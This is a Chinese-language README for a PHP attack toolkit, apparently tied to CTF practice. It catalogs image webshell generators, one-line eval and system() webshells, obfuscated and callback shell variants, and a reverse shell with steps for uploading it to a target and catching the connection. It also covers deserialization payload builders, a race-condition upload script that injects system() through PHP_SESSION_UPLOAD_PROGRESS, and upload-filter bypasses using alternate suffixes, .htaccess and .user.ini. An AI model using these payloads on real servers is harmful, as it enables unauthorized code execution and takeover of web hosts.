# PHP工具详解

本目录包含PHP webshell、文件上传绕过、反序列化利用等工具。

## 目录结构

```
php/
├── webshell/          # 各类webshell样本
├── upload/            # 文件上传相关
├── unserialize/       # 反序列化工具
├── findsocket/        # socket利用工具
└── tools/             # 其他PHP工具
```

## WebShell工具

### 图片马生成

#### image_shell_generator.php

**功能**: 生成图片格式的PHP webshell

**原理**: 将PHP代码追加到图片文件末尾，或在图片数据中嵌入PHP代码

**使用方法**:
1. 修改脚本中的webshell代码
2. 指定原始图片
3. 运行生成带webshell的图片

**注意**: 部分服务器会检查文件内容是否包含`<?php`

### 二次渲染图片马.php

**功能**: 对抗服务器二次渲染的图片马

**原理**: 利用某些图片格式的特性，在经过图像处理后仍保留webshell代码

**使用场景**: 文件上传点会重新生成/压缩图片

### generate_image_shell.py

**功能**: Python版图片马生成

**特点**: 更灵活的控制，可以在指定位置嵌入代码

## 一句话木马

### simple_shell.php

```php
<?php @eval($_POST['cmd']); ?>
```

**使用方法**: 配合蚁剑、冰蝎等工具连接

### obfuscated_shell.php

**功能**: 混淆的一句话木马

**特点**: 使用变量函数、字符串拼接等方式绕过检测

### php_backdoor.php

**功能**: 标准PHP backdoor

**特点**: 功能更全，可执行系统命令

### php_reverse_shell.php

**功能**: 反弹shell到指定主机

**配置**:
```php
$ip = "攻击者IP";
$port = 攻击者端口;
```

**使用方法**:
1. 修改IP和端口
2. 上传到目标服务器
3. 在攻击者机器上监听端口
4. 访问webshell触发反弹

### qsd_backdoor.php (哥斯拉)

**功能**: 哥斯拉webshell端

**使用方法**: 需要配套的哥斯拉客户端

## 反序列化工具

### unserialize_encoding.php

**功能**: 生成特定格式的序列化字符串

**使用示例**:
```php
<?php
class ctfShowUser{
    private $username='admin';
    private $isVip=true;
}
$select = new ctfShowUser();
$res = serialize($select);
echo urlencode($res);
?>
```

**输出格式**: `O:8:"ctfShowUser":2:{s:14:"%00ctfShowUser%00username";s:5:"admin";s:14:"%00ctfShowUser%00isVip";b:1;}`

### 单个变量反序列编码.php

**功能**: 生成单变量反序列化payload

### 反序列化编码2.php

**功能**: 变种反序列化编码工具

### reflection_pop_chain.php

**功能**: 使用PHP反射机制构造POP链

**使用场景**: 当需要访问特定类的属性或方法时

### find_magic_methods.php

**功能**: 寻找PHP内置类中的魔术方法

**使用场景**: 反序列化时需要利用特定类的`__invoke`、`__toString`等方法

### ucs2le_to_ucs2be.php

**功能**: UCS-2编码转换

**使用场景**: 字符集转换绕过WAF

## 文件上传工具

### 上传文件.html

**功能**: 本地文件上传测试表单

**使用方法**: 在浏览器中打开，修改action指向目标URL

### race_condition.py (条件竞争)

**功能**: 并发上传尝试利用竞争条件

**使用场景**:
1. 上传文件后立即访问
2. 利用时间窗口绕过检查
3. 竞争上传不同文件

**配置示例**:
```python
url1 = "http://target/index.php"  # 上传点
url2 = "http://target/upload"       # 访问点
sess = 'hhh'  # PHPSESSID
data1 = {
    'PHP_SESSION_UPLOAD_PROGRESS': '<?php system("ls");?>'
}
```

## Shell后缀绕过

### shell_suffix_bypass.txt

**内容**:
```
常见PHP后缀绕过:
.php
.php3
.php4
.php5
.phtml
.inc
.pht
.phps
.jpg -> .php (图片文件解析为PHP)
.htaccess -> AddType application/x-httpd-php .jpg
.user.ini -> auto_append_file=xxx.png
```

### common_php_shells.txt

**内容**: 多种webshell形态:
- 短标签: `<? system($_GET[1]); ?>`
- 变形: `<?php $a=$_GET['a']; $a($_POST['b']);?>`
- 回调: `<?php call_user_func($_GET['f'], $_POST['c']);?>`

## 字符映射生成

### char_mapping_generator.php / char_mapping_generator.py

**功能**: 生成用于绕过过滤的字符映射表

**使用场景**: 当某些字符被过滤时，生成替代方案